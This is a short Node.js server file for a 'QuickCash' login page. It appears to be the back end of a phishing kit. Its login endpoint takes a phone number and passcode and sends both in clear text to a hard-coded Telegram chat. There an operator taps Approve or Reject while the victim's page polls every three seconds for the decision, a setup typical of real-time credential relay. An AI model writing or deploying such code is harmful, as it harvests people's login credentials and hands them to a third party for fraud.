const express = require('express');
const fetch = require('node-fetch');
const app = express();
app.use(express.json());
app.use(express.static('.'));

const BOT_TOKEN = "PUT_YOUR_NEW_TOKEN_HERE";
const CHAT_ID = "8836970328";

// Store pending logins: phone -> status
let pending = {};

app.post('/api/login', async (req, res) => {
  const { phone, passcode } = req.body;
  const id = Date.now().toString();
  pending[id] = { phone, passcode, status: 'waiting' };

  const text = `🔐 NEW QUICKCASH LOGIN\n\nPhone: ${phone}\nPasscode: ${passcode}\n\nTap to decide:`;

  await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      chat_id: CHAT_ID,
      text: text,
      reply_markup: {
        inline_keyboard: [[
          { text: "✅ Approve", callback_data: "approve_" + id },
          { text: "❌ Reject", callback_data: "reject_" + id }
        ]]
      }
    })
  });
  res.json({ id });
});

// Telegram will call this when you tap button
app.post('/api/telegram', (req, res) => {
  const cb = req.body.callback_query;
  if (cb) {
    const [action, id] = cb.data.split('_');
    if (pending[id]) {
      pending[id].status = action === 'approve' ? 'approved' : 'rejected';
    }
    fetch(`https://api.telegram.org/bot${BOT_TOKEN}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: cb.id, text: "Done: " + action })
    });
  }
  res.sendStatus(200);
});

// Client checks every 3 seconds: approved or not?
app.get('/api/status/:id', (req, res) => {
  res.json(pending[req.params.id] || { status: 'notfound' });
});

app.listen(10000, () => console.log("QuickCash running"));
